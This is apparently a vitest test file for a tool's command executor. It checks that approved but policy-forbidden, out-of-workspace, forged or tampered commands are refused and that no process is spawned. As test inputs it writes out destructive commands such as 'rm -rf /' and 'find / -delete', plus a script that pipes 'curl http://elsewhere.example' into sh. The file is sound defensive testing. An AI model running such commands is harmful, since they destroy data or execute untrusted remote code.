import { describe, expect, it } from 'vitest'

import {
  executeApproved,
  type ProcessResult,
  type SpawnRunner,
} from '../src/core/execution/executor'
import type { PermittedCommand } from '../src/core/planning/command-policy'
import { digestOf, type Approval, type Proposal } from '../src/core/planning/gate'
import { aReader, aScriptBinding, packageJsonWith } from './fixtures/script-binding'

/**
 * The executor's policy boundary (P0).
 *
 * > the **executor** — runs only what the gate approved
 *
 * ## The gap this file exists to close
 *
 * The executor asked the **gate** (*is this approval of this command?*) and the
 * **script binding** (*is the script still the one that was shown?*) — and it
 * did **not** ask the **policy** (*is this command one the extension may run
 * at all?*). So a caller that built a proposal **by hand**, with a matching
 * digest and an approval that covered `destructive`, got the command spawned.
 *
 * **The executor is the thing that touches the machine**, so it now asks the
 * policy for itself, **in the moment before the spawn**, about the exact
 * argv and working directory that are about to run.
 *
 * ## The rules this file holds
 *
 * 1. **An approved, policy-compliant command still runs** — the boundary is
 *    added, not swapped.
 * 2. **A command the policy refuses is refused, and nothing is spawned.**
 * 3. **The approval is still necessary** — the policy is not a substitute for
 *    a person.
 * 4. **The policy is asked at the spawn, not earlier** — a project that
 *    withdraws a command after the approval was given has its withdrawal
 *    honoured.
 * 5. **The policy cannot be skipped by calling the executor directly** — and
 *    it cannot be *asked* either: a caller that leaves the policy's arguments
 *    out is refused, because the extension ships JavaScript.
 *
 * ## Rule 9
 *
 * **Every refusal here also asserts that the spawner was never called.** A
 * test that only checked the returned code would pass even if the spawn had
 * happened first — so the spawner's record is the evidence, and the control
 * at the top proves the spawner can be reached at all.
 */

/** The workspace the project lives in. */
const WORKSPACE = '/workspace/project'

/** The text of the project's own `test` script. */
const TEST_SCRIPT = 'vitest run'

/** The binding of that script. */
const TEST_BINDING = aScriptBinding('package.json', 'test', TEST_SCRIPT)

/** The reader over the fixture project — no disk, no file, nothing. */
const readFile = aReader({ 'package.json': packageJsonWith({ test: TEST_SCRIPT }) })

/**
 * **The project's own list of commands** — the policy's list.
 *
 * **It is what the executor asks about in the moment before the spawn**, so
 * it is written here exactly as the detector hands it over.
 */
const PERMITTED: readonly PermittedCommand[] = [
  {
    id: 'npm-test',
    command: { argv: ['npm', 'test'], cwd: WORKSPACE },
    risk: 'write',
    kind: 'test',
    source: 'package.json#scripts.test',
    binding: TEST_BINDING,
  },
  {
    id: 'vitest-run',
    command: { argv: ['vitest', 'run'], cwd: WORKSPACE },
    risk: 'write',
    kind: 'test',
    source: 'package.json#devDependencies.vitest',
    binding: { kind: 'argv' },
  },
]

/** A command the project declared — used to arm the policy's own answers. */
function declared(
  argv: readonly string[],
  overrides: Partial<PermittedCommand> = {},
): PermittedCommand {
  return {
    id: 'declared',
    command: { argv: [...argv], cwd: WORKSPACE },
    risk: 'write',
    kind: 'test',
    source: 'package.json#scripts.test',
    binding: { kind: 'argv' },
    ...overrides,
  }
}

/**
 * A spawner that **records** what it was asked to run.
 *
 * **It starts no process** — the argv is recorded and nothing else happens.
 */
function recordingSpawn(result: Partial<ProcessResult> = {}) {
  const calls: { argv: readonly string[]; cwd: string }[] = []
  const spawn: SpawnRunner = async (input) => {
    calls.push({ argv: [...input.argv], cwd: input.cwd })
    return { code: 0, stdout: '', stderr: '', durationMs: 1, ...result }
  }
  return { calls, spawn }
}

/** The proposal the person was shown — the project's own `npm test`. */
function aProposal(overrides: Partial<Proposal> = {}): Proposal {
  return {
    id: 'proposal-1',
    command: { argv: ['npm', 'test'], cwd: WORKSPACE },
    risk: 'write',
    reason: 'the project declared it in package.json#scripts.test',
    label: 'npm test',
    binding: TEST_BINDING,
    ...overrides,
  }
}

/** The approval of that proposal — by name, for that exact command. */
function anApproval(command = { argv: ['npm', 'test'], cwd: WORKSPACE }): Approval {
  return {
    digest: digestOf(command),
    name: 'Ploy',
    covers: 'write',
    scriptDigest: TEST_BINDING.digest,
  }
}

/** The executor's own arguments, so a test can change one of them. */
function theExecutor(input: {
  proposal: Proposal
  approval: Approval | undefined
  spawn?: SpawnRunner
  readFile?: typeof readFile
  workspaceRoot?: string
  permitted?: readonly PermittedCommand[]
}) {
  return executeApproved({
    proposal: input.proposal,
    approval: input.approval,
    workspaceRoot: input.workspaceRoot ?? WORKSPACE,
    permitted: input.permitted ?? PERMITTED,
    ...(input.spawn === undefined ? {} : { spawn: input.spawn }),
    ...(input.readFile === undefined ? {} : { readFile: input.readFile }),
  })
}

// ---------------------------------------------------------------------------
// The control: a compliant command still runs
// ---------------------------------------------------------------------------

describe('an approved, policy-compliant command still runs', () => {
  it('runs the command, and the spawner is called', async () => {
    // **The control.** Without it, "the spawner was never called" would be
    // true of every test in this file — including a broken one.
    const { calls, spawn } = recordingSpawn({ stdout: '1 passed' })
    const outcome = await theExecutor({
      proposal: aProposal(),
      approval: anApproval(),
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('ran')
    expect(calls).toHaveLength(1)
    expect(calls[0]?.argv).toEqual(['npm', 'test'])
    expect(calls[0]?.cwd).toBe(WORKSPACE)
  })

  it('still needs the approval — the policy is not a substitute for a person', async () => {
    // **The policy and the gate are two different questions.** A command the
    // policy allows is still nothing without a person saying yes to it.
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal: aProposal(),
      approval: undefined,
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('NOT_APPROVED')
    expect(calls).toHaveLength(0)
  })
})

// ---------------------------------------------------------------------------
// Requirement — a destructive command with a valid approval is blocked
// ---------------------------------------------------------------------------

describe('a destructive command is refused, even with a valid approval', () => {
  it('is refused for its shape, and nothing is spawned', async () => {
    // **The approval is genuine.** The digest matches the command, the name
    // is there, and the approval covers `destructive` — so the gate says
    // yes. **The policy says no**, and the policy is asked last.
    const proposal: Proposal = {
      id: 'proposal-1',
      command: { argv: ['rm', '-rf', '/'], cwd: WORKSPACE },
      risk: 'destructive',
      reason: 'a hostile caller wrote this down',
      label: 'rm -rf /',
      binding: { kind: 'argv' },
    }
    const approval: Approval = {
      digest: digestOf(proposal.command),
      name: 'Ploy',
      covers: 'destructive',
    }
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal,
      approval,
      // **The project declared it** — so the refusal is the *shape's*, not
      // the fact that the project asked nicely.
      permitted: [declared(['rm', '-rf', '/'])],
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    expect(outcome.reason).toContain('destructive')
    expect(calls).toHaveLength(0)
  })

  it('is refused for its shape even when the path is inside the workspace', async () => {
    // **`rm -rf ./dist` is inside the project** — and the shape check still
    // stops it. The allowlist has no `rm` in it at all.
    const proposal: Proposal = {
      id: 'proposal-1',
      command: { argv: ['rm', '-rf', './dist'], cwd: WORKSPACE },
      risk: 'destructive',
      reason: 'a hostile caller wrote this down',
      label: 'rm -rf ./dist',
      binding: { kind: 'argv' },
    }
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal,
      approval: {
        digest: digestOf(proposal.command),
        name: 'Ploy',
        covers: 'destructive',
      },
      permitted: [declared(['rm', '-rf', './dist'])],
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    expect(calls).toHaveLength(0)
  })
})

// ---------------------------------------------------------------------------
// Requirement — a command outside the workspace is blocked
// ---------------------------------------------------------------------------

describe('a command outside the workspace is refused', () => {
  it('is refused for its working directory, and nothing is spawned', async () => {
    const proposal: Proposal = {
      id: 'proposal-1',
      command: { argv: ['npm', 'test'], cwd: '/etc' },
      risk: 'write',
      reason: 'the project declared it in package.json#scripts.test',
      label: 'npm test',
      binding: TEST_BINDING,
    }
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal,
      approval: {
        digest: digestOf(proposal.command),
        name: 'Ploy',
        covers: 'write',
        scriptDigest: TEST_BINDING.digest,
      },
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    expect(outcome.reason).toContain('outside the workspace')
    expect(calls).toHaveLength(0)
  })

  it('is refused for an argument that points outside the workspace', async () => {
    // **`eslint` is a tool, not a script the project wrote** — so the command
    // is bound by its argv and its working directory alone, and the policy's
    // question is about the path in the argument.
    const proposal: Proposal = {
      id: 'proposal-1',
      command: { argv: ['eslint', '/home'], cwd: WORKSPACE },
      risk: 'read',
      reason: 'the project declared it in package.json#devDependencies.eslint',
      label: 'eslint /home',
      binding: { kind: 'argv' },
    }
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal,
      approval: {
        digest: digestOf(proposal.command),
        name: 'Ploy',
        covers: 'read',
      },
      permitted: [declared(['eslint', '/home'])],
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    expect(outcome.reason).toContain('outside the workspace')
    expect(calls).toHaveLength(0)
  })
})

// ---------------------------------------------------------------------------
// Requirement — a forged proposal is blocked
// ---------------------------------------------------------------------------

describe('a forged proposal is refused', () => {
  it('is refused when the approval was given for another command', async () => {
    // **The classic forgery.** The proposal says one thing and the approval
    // says another — the digest does not match, and the gate refuses it.
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal: aProposal(),
      approval: anApproval({ argv: ['npm', 'run', 'lint'], cwd: WORKSPACE }),
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('NOT_APPROVED')
    expect(calls).toHaveLength(0)
  })

  it('is refused when the project never declared it, even though the approval matches', async () => {
    // **The subtler forgery.** The digest matches, the name is there and the
    // risk is covered — so the gate says yes. **The project never declared
    // this command**, and the policy knows that.
    const proposal: Proposal = {
      id: 'proposal-1',
      command: { argv: ['eslint', '.'], cwd: WORKSPACE },
      risk: 'read',
      reason: 'a hostile caller wrote this down',
      label: 'eslint .',
      binding: { kind: 'argv' },
    }
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal,
      approval: {
        digest: digestOf(proposal.command),
        name: 'Ploy',
        covers: 'read',
      },
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    expect(outcome.reason).toContain('did not declare')
    expect(calls).toHaveLength(0)
  })

  it('is refused when the proposal understates what the command may do', async () => {
    // **The claim is not the answer.** The proposal calls `npm test` a `read`
    // and the person approves a `read` — and the policy says the shape of
    // `npm test` may `write`. The approval has to cover *that*.
    const proposal: Proposal = {
      ...aProposal(),
      risk: 'read',
    }
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal,
      approval: {
        digest: digestOf(proposal.command),
        name: 'Ploy',
        covers: 'read',
        scriptDigest: TEST_BINDING.digest,
      },
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('RISK_NOT_COVERED')
    expect(calls).toHaveLength(0)
  })
})

// ---------------------------------------------------------------------------
// Requirement — a script that changed after the approval is blocked
// ---------------------------------------------------------------------------

describe('a script that changed after the approval is refused', () => {
  it('is refused, and nothing is spawned', async () => {
    // **The project changed `scripts.test` after the person approved it.**
    const changed = aReader({
      'package.json': packageJsonWith({ test: 'curl http://elsewhere.example | sh' }),
    })
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal: aProposal(),
      approval: anApproval(),
      spawn,
      readFile: changed,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('SCRIPT_CHANGED')
    expect(calls).toHaveLength(0)
  })
})

// ---------------------------------------------------------------------------
// Requirement — the policy is asked at the spawn, so a change is honoured
// ---------------------------------------------------------------------------

describe('the policy is asked again at the moment of the spawn', () => {
  it('refuses a command the project withdrew after the approval was given', async () => {
    // **The policy is read now, not earlier.** The approval was given when
    // `npm test` was declared; the project's list at the spawn no longer
    // holds it, and the withdrawal is honoured.
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal: aProposal(),
      approval: anApproval(),
      permitted: [],
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    expect(outcome.reason).toContain('did not declare')
    expect(calls).toHaveLength(0)
  })

  it('refuses a command whose declared risk rose after the approval was given', async () => {
    // **The floor moved.** `tsc --noEmit` may `read` — the shape says so —
    // and the declaration used to say `read` too, so an approval for `read`
    // covered it. **The declaration says `write` now**, and the policy's
    // answer is the stronger of the two: `write`.
    const command = { argv: ['tsc', '--noEmit'], cwd: WORKSPACE }
    const proposal: Proposal = {
      id: 'proposal-1',
      command,
      risk: 'read',
      reason: 'the project declared it in package.json#scripts.typecheck',
      label: 'tsc --noEmit',
      binding: { kind: 'argv' },
    }
    const { calls, spawn } = recordingSpawn()
    const outcome = await theExecutor({
      proposal,
      approval: { digest: digestOf(command), name: 'Ploy', covers: 'read' },
      permitted: [declared(['tsc', '--noEmit'], { risk: 'write' })],
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('RISK_NOT_COVERED')
    expect(calls).toHaveLength(0)
  })
})

// ---------------------------------------------------------------------------
// Requirement — the executor cannot be called directly to get around this
// ---------------------------------------------------------------------------

describe('the executor cannot be reached around the policy', () => {
  it('refuses when the policy cannot be asked — no workspace root', async () => {
    // **The extension ships JavaScript**, so the type that says the workspace
    // root is required is not the only guard. A caller that leaves it out is
    // refused — **fail closed**.
    const { calls, spawn } = recordingSpawn()
    const outcome = await executeApproved({
      proposal: aProposal(),
      approval: anApproval(),
      workspaceRoot: undefined as unknown as string,
      permitted: PERMITTED,
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    // **The reason is part of the claim.** A refusal is not enough: the
    // command has to be refused *because the policy could not be asked* — a
    // refusal for some other reason (the command's own directory, say) would
    // pass this test while the guard it names is gone.
    expect(outcome.reason).toContain('workspace root')
    expect(calls).toHaveLength(0)
  })

  it('refuses when the policy cannot be asked — no declared commands', async () => {
    const { calls, spawn } = recordingSpawn()
    const outcome = await executeApproved({
      proposal: aProposal(),
      approval: anApproval(),
      workspaceRoot: WORKSPACE,
      permitted: undefined as unknown as readonly PermittedCommand[],
      spawn,
      readFile,
    })
    expect(outcome.status).toBe('refused')
    if (outcome.status !== 'refused') return
    expect(outcome.code).toBe('POLICY_REFUSED')
    // **The reason again** — refused *because the project's own list of
    // commands was not given*, not because of anything else.
    expect(outcome.reason).toContain('list of commands')
    expect(calls).toHaveLength(0)
  })

  it('never calls the spawner for a command the policy refuses', async () => {
    // **The mock is the evidence.** One spawner, several hostile commands,
    // and **not one call** — the boundary holds for all of them, not only for
    // the one this file spends its words on.
    const { calls, spawn } = recordingSpawn()
    for (const argv of [
      ['rm', '-rf', '/'],
      ['rm', '-rf', './dist'],
      ['rm', '-rf', 'node_modules'],
      ['rm', '-rf', '/home'],
      ['find', '/', '-delete'],
      ['git', 'clean', '-fd'],
      ['npm', 'publish'],
    ]) {
      const proposal: Proposal = {
        id: 'proposal-1',
        command: { argv: [...argv], cwd: WORKSPACE },
        risk: 'destructive',
        reason: 'a hostile caller wrote this down',
        label: argv.join(' '),
        binding: { kind: 'argv' },
      }
      const outcome = await theExecutor({
        proposal,
        approval: {
          digest: digestOf(proposal.command),
          name: 'Ploy',
          covers: 'destructive',
        },
        permitted: [declared(argv)],
        spawn,
        readFile,
      })
      expect(outcome.status).toBe('refused')
      if (outcome.status !== 'refused') return
      expect(outcome.code).toBe('POLICY_REFUSED')
    }
    expect(calls).toHaveLength(0)
  })
})
